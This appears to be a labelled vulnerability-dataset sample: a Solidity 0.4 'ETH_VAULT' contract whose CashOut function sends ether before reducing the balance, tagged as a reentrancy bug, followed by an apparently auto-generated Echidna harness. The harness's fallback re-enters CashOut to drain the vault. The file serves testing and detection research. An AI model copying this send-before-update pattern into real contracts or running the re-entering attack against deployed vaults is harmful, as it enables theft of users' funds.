/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 41
 */

pragma solidity ^0.4.19;

contract ETH_VAULT
{
    mapping (address => uint) public balances;
    
    uint public MinDeposit = 1 ether;
    
    Log TransferLog;
    
    function ETH_VAULT(address _log)
    public 
    {
        TransferLog = Log(_log);
    }
    
    function Deposit()
    public
    payable
    {
        if(msg.value > MinDeposit)
        {
            balances[msg.sender]+=msg.value;
            TransferLog.AddMessage(msg.sender,msg.value,"Deposit");
        }
    }
    
    function CashOut(uint _am)
    public
    payable
    {
        if(_am<=balances[msg.sender])
        {
            // <yes> <report> REENTRANCY
            if(msg.sender.call.value(_am)())
            {
                balances[msg.sender]-=_am;
                TransferLog.AddMessage(msg.sender,_am,"CashOut");
            }
        }
    }
    
    function() public payable{}    
    
}

contract Log 
{
   
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }
    
    Message[] public History;
    
    Message LastMsg;
    
    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.19;

contract EchidnaHarness {
    ETH_VAULT public vault;
    uint256 public deposited;
    uint256 public withdrawn;

    function EchidnaHarness() public payable {
        Log log = new Log();
        vault = new ETH_VAULT(address(log));
        vault.Deposit.value(2 ether)();  // attacker deposits 2 ETH
        deposited = 2 ether;
    }

    function attack() public {
        vault.CashOut(1 ether);
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(vault).balance >= 1 ether) {
            vault.CashOut(1 ether); // re-enter before balance is decremented
        }
    }
}
